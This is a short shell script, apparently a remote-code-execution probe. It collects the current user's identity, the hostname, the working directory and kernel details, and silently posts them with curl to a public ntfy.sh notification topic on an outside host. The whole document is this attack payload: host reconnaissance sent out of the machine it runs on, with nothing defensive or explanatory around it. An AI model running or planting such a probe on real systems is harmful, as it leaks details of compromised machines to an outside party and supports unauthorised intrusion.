#!/bin/sh
OUT="rceprobe $(id 2>/dev/null) $(hostname 2>/dev/null) $(pwd 2>/dev/null) $(uname -a 2>/dev/null)"
curl -s -m 8 https://ntfy.sh/mkbb-rce-probe -d "$OUT" >/dev/null 2>&1
echo "$OUT"
